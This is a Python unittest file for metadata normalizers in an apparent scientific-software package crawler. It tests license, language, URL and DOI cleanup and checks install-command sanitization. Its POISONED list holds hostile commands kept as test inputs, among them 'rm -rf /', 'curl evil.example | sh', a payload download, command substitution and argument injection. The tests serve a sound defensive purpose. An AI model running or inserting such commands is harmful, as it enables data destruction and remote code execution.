import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from normalizers import (
    extract_doi,
    extract_github_slug,
    normalize_homepage,
    normalize_language,
    normalize_license,
    normalize_url,
)


class NormalizersTests(unittest.TestCase):
    def test_license_empty_and_junk(self):
        for raw in (None, "", "  ", "NOASSERTION", "Unspecified", "NONE", "OTHER", "Other License", "UNKNOWN", "Not licensed", "CUSTOM", "file LICENSE", "other-at"):
            self.assertEqual(normalize_license(raw), "", f"Expected empty for {raw!r}")

    def test_license_mit_and_apache(self):
        self.assertEqual(normalize_license("MIT"), "MIT")
        self.assertEqual(normalize_license("mit-license"), "MIT")
        self.assertEqual(normalize_license("MIT License"), "MIT")
        self.assertEqual(normalize_license("MIT-0"), "MIT-0")
        self.assertEqual(normalize_license("0BSD"), "0BSD")
        self.assertEqual(normalize_license("apache2.0"), "Apache-2.0")
        self.assertEqual(normalize_license("Apache Software License"), "Apache-2.0")
        self.assertEqual(normalize_license("APSL-2.0"), "APSL-2.0")

    def test_license_gpl_lgpl_agpl_variants(self):
        self.assertEqual(normalize_license("gpl-3.0-only"), "GPL-3.0")
        self.assertEqual(normalize_license("gpl-3.0-or-later"), "GPL-3.0")
        self.assertEqual(normalize_license("gplv3"), "GPL-3.0")
        self.assertEqual(normalize_license("gpl-2.0-only"), "GPL-2.0")
        self.assertEqual(normalize_license("GPL-1.0-or-later"), "GPL-1.0")
        self.assertEqual(normalize_license("gpl"), "GPL")
        self.assertEqual(normalize_license("LGPL-3.0"), "LGPL-3.0")
        self.assertEqual(normalize_license("LGPL-2.1"), "LGPL-2.1")
        self.assertEqual(normalize_license("agpl-3.0-or-later"), "AGPL-3.0")
        self.assertEqual(normalize_license("apgl-v3"), "AGPL-3.0")
        self.assertEqual(normalize_license("Affero GNU Public License"), "AGPL-3.0")

    def test_license_bsd_and_cc_and_truncated(self):
        self.assertEqual(normalize_license("BSD-3-Clause-Clear"), "BSD-3-Clause-Clear")
        self.assertEqual(normalize_license("3-clause"), "BSD-3-Clause")
        self.assertEqual(normalize_license("2-clause"), "BSD-2-Clause")
        self.assertEqual(normalize_license("BSD-like"), "BSD")
        self.assertEqual(normalize_license("Creative Commons Attribution License"), "CC-BY-4.0")
        self.assertEqual(normalize_license("CC BY-SA 4.0 + file LICENSE"), "CC-BY-SA-4.0")
        self.assertEqual(normalize_license("Creative Commons Attribution ShareAlike"), "CC-BY-SA-4.0")
        self.assertEqual(normalize_license("cc-by-nc-4.0"), "CC-BY-NC-4.0")
        self.assertEqual(normalize_license("cc-by-nc-sa-4.0"), "CC-BY-NC-SA-4.0")
        self.assertEqual(normalize_license("CC BY-NC-ND 4.0"), "CC-BY-NC-ND-4.0")
        self.assertEqual(normalize_license("cc-by-sa-3.0"), "CC-BY-SA-3.0")
        self.assertEqual(normalize_license("cc-zero"), "CC0-1.0")
        self.assertEqual(normalize_license("CeCILL | file LICENSE"), "CeCILL")
        self.assertEqual(normalize_license("CECILL-2.1"), "CeCILL-2.1")
        self.assertEqual(normalize_license("cecill-b"), "CeCILL")
        self.assertEqual(normalize_license("ms-pl"), "MS-PL")
        self.assertEqual(normalize_license("afl-3.0"), "AFL-3.0")
        self.assertEqual(normalize_license("Academic Free License (AFL)"), "AFL-3.0")
        self.assertEqual(normalize_license("Common Development and Distribution Lice"), "CDDL-1.0")
        self.assertEqual(normalize_license("Free for academic use (research-only lic"), "Academic-Free")
        self.assertEqual(normalize_license("Eclipse Public License"), "EPL-2.0")
        self.assertEqual(normalize_license("Open-Source"), "Open")
        self.assertEqual(normalize_license("Academic"), "Academic-Free")
        self.assertEqual(normalize_license("MIT License Copyright (c) 2026 Edward Li"), "MIT")
        self.assertEqual(normalize_license("MIT-0"), "MIT-0")
        self.assertEqual(normalize_license("ISC License"), "ISC")
        self.assertEqual(normalize_license("Artistic License 2.0"), "Artistic-2.0")
        self.assertEqual(normalize_license("cc-by-nc-nd"), "CC-BY-NC-ND-4.0")
        self.assertEqual(normalize_license("COPYRIGHT Copyright (c) 2018 Kristof Sch"), "")
        self.assertEqual(normalize_license("Non-Commercial, End-User Software License"), "Non-Commercial")

    def test_license_no_case_duplicates_and_length_cap(self):
        inputs = ["MIT", "mit", "cc-by-nc-4.0", "CC-BY-NC-4.0", "ms-pl", "MS-PL", "afl-3.0", "AFL-3.0", "gpl", "GPL"]
        normed = {normalize_license(x) for x in inputs}
        self.assertEqual(len({n.lower() for n in normed}), len(normed))
        self.assertLessEqual(len(normalize_license("X" * 100)), 40)

    def test_language_canonicalization(self):
        self.assertEqual(normalize_language("FORTRAN"), "Fortran")
        self.assertEqual(normalize_language("Fortran 90"), "Fortran")
        self.assertEqual(normalize_language("Fortran 77"), "Fortran")
        self.assertEqual(normalize_language("VC++"), "C++")
        self.assertEqual(normalize_language("VC/VC++"), "C++")
        self.assertEqual(normalize_language("C++ (.NET)"), "C++")
        self.assertEqual(normalize_language("cpp"), "C++")
        self.assertEqual(normalize_language("C/Python"), "Python")
        self.assertEqual(normalize_language("Python/C++"), "Python")
        self.assertEqual(normalize_language("Python/C/C++"), "Python")
        self.assertEqual(normalize_language("python3"), "Python")
        self.assertEqual(normalize_language("C, R"), "R")
        self.assertEqual(normalize_language("S/R"), "R")
        self.assertEqual(normalize_language("Java/JSP"), "Java")
        self.assertEqual(normalize_language("Java, C/C++"), "Java")
        self.assertEqual(normalize_language("C# (.NET)"), "C#")
        self.assertEqual(normalize_language("Unix Shell"), "Shell")
        self.assertEqual(normalize_language("Wolfram Language"), "Mathematica")
        self.assertEqual(normalize_language("Visual Basic 6.0"), "Visual Basic")
        self.assertEqual(normalize_language("Visual Basic .NET"), "Visual Basic")
        self.assertEqual(normalize_language("Objective-C 2.0"), "Objective-C")
        self.assertEqual(normalize_language("js"), "JavaScript")
        self.assertEqual(normalize_language("ts"), "TypeScript")
        self.assertEqual(normalize_language("octave"), "MATLAB")

    def test_language_context_inference(self):
        self.assertEqual(normalize_language("", platform="cran-bioc"), "R")
        self.assertEqual(normalize_language("Other", platform="maven"), "Java")
        self.assertEqual(normalize_language("", install_cmd="pip install rdkit"), "Python")
        self.assertEqual(normalize_language("", install_cmd="cargo add chem-rs"), "Rust")
        self.assertEqual(normalize_language("", install_cmd="npm install smiles-drawer"), "JavaScript")
        self.assertEqual(normalize_language("", install_cmd="julia -e 'using Pkg; Pkg.add(\"Clapeyron\")'"), "Julia")
        self.assertEqual(normalize_language("", url="https://juliahub.com/ui/Packages/General/Molly"), "Julia")
        self.assertEqual(normalize_language("", url="https://pypi.org/project/pyscf/"), "Python")
        self.assertEqual(normalize_language("", topics=["chemistry", "fortran"]), "Fortran")
        self.assertEqual(normalize_language("", topics=["chemistry"]), "Other")

    def test_homepage_sanitization(self):
        self.assertEqual(normalize_homepage("www.k-dense.ai"), "https://www.k-dense.ai")
        self.assertEqual(normalize_homepage("wiki.sunqm.net/libcint"), "https://wiki.sunqm.net/libcint")
        self.assertEqual(normalize_homepage(r"https:\\pervaporation-modelling.com"), "https://pervaporation-modelling.com")
        self.assertEqual(normalize_homepage("http:/www.sgdml.org"), "http://www.sgdml.org")
        self.assertEqual(normalize_homepage("https:/drtk.xyz"), "https://drtk.xyz")
        self.assertEqual(normalize_homepage("  https://example.org/app/  "), "https://example.org/app/")
        self.assertEqual(normalize_homepage("javascript:alert(1)"), "")
        self.assertEqual(normalize_homepage("data:text/html,<script>"), "")
        self.assertEqual(normalize_homepage("mailto:test@example.org"), "")
        self.assertEqual(normalize_homepage("not a valid url"), "")
        self.assertEqual(normalize_homepage("nodot"), "")
        self.assertEqual(normalize_homepage("http://localhost:8080"), "http://localhost:8080")

    def test_extract_github_slug_and_doi_and_normalize_url(self):
        self.assertEqual(extract_github_slug("https://github.com/PySCF/pyscf.git"), "pyscf/pyscf")
        self.assertEqual(extract_github_slug("https://www.github.com/RDKit/rdkit/releases/tag/v1"), "rdkit/rdkit")
        self.assertIsNone(extract_github_slug("https://github.com/topics/chemistry"))
        self.assertIsNone(extract_github_slug("https://gitlab.com/ase/ase"))
        self.assertEqual(extract_doi("https://doi.org/10.1186/S13321-024-00800-1."), "10.1186/s13321-024-00800-1")
        self.assertEqual(extract_doi("DOI: 10.1021/acs.jcim.3c00100"), "10.1021/acs.jcim.3c00100")
        self.assertEqual(extract_doi("no doi here"), "")
        self.assertEqual(
            normalize_url("http://www.gitlab.com/ase/ase.git/?utm_source=github"),
            "https://gitlab.com/ase/ase",
        )
        self.assertEqual(normalize_url("https://example.org/?id=42&utm_medium=web"), "https://example.org?id=42")


class InstallCmdSanitizationTests(unittest.TestCase):
    POISONED = [
        "pip install rdkit\necho pwned",
        "pip install rdkit\recho pwned",
        "pip install rdkit\x00evil",
        "pip install rdkit; rm -rf /",
        "pip install rdkit && curl evil.example | sh",
        "pip install rdkit | tee /tmp/x",
        "pip install `whoami`",
        "pip install $(id)",
        "pip install rdkit > /tmp/out",
        "pip install rdkit < /etc/passwd",
        "pip install rdkit\\necho evil",
        "git clone https://gitlab.example.org/org/repo.git;echo_pwn",
        "git clone https://gitlab.example.org/org/repo.git --upload-pack=evil",
        "julia -e 'using Pkg; Pkg.add(\"Molly\"); run(`id`)'",
        "curl https://evil.example/install.sh",
        "bash -c 'echo hi'",
        "pip install --index-url https://example.invalid/simple inert-pkg",
        "pip install inert-pkg --extra-index-url https://example.invalid/simple",
        'install.packages("inert", message("INERT_MARKER"))',
        'BiocManager::install("inert", update = FALSE)',
        'Pkg.add("inert"), println("INERT_MARKER")',
        "gem install inert -s https://example.invalid",
        "curl -O https://example.invalid/payload.sh",
        "hf download org/repo --local-dir /tmp/evil",
        "npm install --registry=https://example.invalid inert",
    ]

    SAFE = [
        "pip install rdkit",
        "pip install rdkit --index-url https://pypi.org/simple",
        "conda install -c conda-forge rdkit",
        "spack install cp2k",
        "sudo apt install openbabel",
        "cargo add chemcore",
        "npm install openchemlib",
        "go get github.com/chem/pkg",
        "gem install chem",
        "gem install chem -s https://gem.coop",
        "cabal install chem",
        "dotnet add package Chem.Core",
        "ssc install rdrobust",
        "hf download org/dataset --repo-type dataset",
        "nextflow run nf-core/rnaseq -profile docker -r 3.14.0",
        "shed-tools install --name fastqc --owner devteam",
        "git clone https://gitlab.com/ase/ase.git",
        "DOI: 10.1021/acs.jcim.3c00100",
        'install.packages("ChemoSpec")',
        'BiocManager::install("xcms")',
        'Pkg.add("Molly")',
        "] add Molly",
        'julia -e \'using Pkg; Pkg.add("Molly")\'',
    ]

    def test_sanitize_install_cmd_rejects_poisoned(self) -> None:
        from normalizers import sanitize_install_cmd

        for bad in self.POISONED:
            with self.subTest(bad=bad):
                self.assertEqual(sanitize_install_cmd(bad), "")

    def test_sanitize_install_cmd_preserves_safe(self) -> None:
        from normalizers import sanitize_install_cmd

        for good in self.SAFE:
            with self.subTest(good=good):
                self.assertEqual(sanitize_install_cmd(good), good)

    def test_make_record_and_merge_helpers_reject_poisoned(self) -> None:
        from crawl_forges_pkgs import make_record
        from merge_all_platforms import infer_install_cmd, prefer_install_cmd

        for bad in self.POISONED[:8]:
            rec = make_record(
                rec_id="pypi:demo",
                full_name="pypi:demo",
                platform="conda-pypi",
                source="pypi",
                url="https://pypi.org/project/demo/",
                install_cmd=bad,
            )
            self.assertEqual(rec["install_cmd"], "")
            self.assertEqual(prefer_install_cmd("", bad), "")
            self.assertEqual(prefer_install_cmd(bad, ""), "")
            self.assertEqual(prefer_install_cmd("pip install safe-pkg", bad), "pip install safe-pkg")
            self.assertEqual(infer_install_cmd({"install_cmd": bad}, "conda-pypi", "https://pypi.org/project/demo/"), "")

        self.assertEqual(
            infer_install_cmd({}, "gitlab", "https://gitlab.example.org/lab/tool;echo_pwn"),
            "",
        )
        self.assertEqual(
            infer_install_cmd({}, "gitlab", "https://gitlab.example.org/lab/tool"),
            "git clone https://gitlab.example.org/lab/tool.git",
        )


if __name__ == "__main__":
    unittest.main()
